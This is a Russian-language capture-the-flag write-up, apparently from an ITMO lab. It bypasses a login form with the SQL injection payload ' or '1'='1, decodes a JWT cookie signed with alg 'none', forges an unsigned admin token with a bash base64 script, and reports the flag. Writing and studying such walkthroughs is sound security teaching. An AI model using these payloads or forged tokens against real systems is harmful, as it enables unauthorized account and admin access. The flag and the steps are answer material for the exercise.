1/ На начальной странице располоагется форма регистрации, проверим её на уязвимость SQL Injection, введя Username = "a" и Password = "b' test":

![1-test](1-test.png)

Разработчики сплоховали и не защитились от этой уязвимости.

2/ Войдём, введя Username = "a" и Password = "b' or '1'='1".

Тогда в БД придёт запрос вида username = 'a' and password = 'b' or '1'='1', который всегда true.

Результат:
![2-profile](2-profile.png)

3/ В куках есть ключ auth с JWT токеном "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxIiwidXNlcm5hbWUiOiJzdHVkZW50IiwibmFtZSI6IklUTU8gU3R1ZGVudCIsInJvbGUiOiJ1c2VyIiwiaWF0IjoxNzgxOTc2NTE5fQ."

Его payload: "{"sub":"1","username":"student","name":"ITMO Student","role":"user","iat":1781974649}"

Декодирование зазаголовка:
echo "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0" | base64 -d
-> "{"alg":"none","typ":"JWT"}"

Алгоритм подписи установлен в `none`, а значит подпись не проверяется, ошибка.

4/ Создадим токена с ролью admin:

HEADER='{"alg":"none","typ":"JWT"}'
HEADER_B64=$(echo -n "$HEADER" | base64 | tr '+/' '-_' | tr -d '=')

PAYLOAD='{"sub":"1","username":"admin","name":"Admin","role":"admin","iat":1781974649}'
PAYLOAD_B64=$(echo -n "$PAYLOAD" | base64 | tr '+/' '-_' | tr -d '=')

TOKEN="${HEADER_B64}.${PAYLOAD_B64}."

Результат: "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxIiwidXNlcm5hbWUiOiJhZG1pbiIsIm5hbWUiOiJBZG1pbiIsInJvbGUiOiJhZG1pbiIsImlhdCI6MTc4MTk3NDY0OX0.".

5/ Вставим новый токен в куки:

![3-admin](3-admin.png)

Теперь пользователь обладает ролью админа, что позволяет перейти в /admin:

![4-admin](4-admin.png)

Результат: ITMO{sql_injection_to_unsigned_jwt_admin}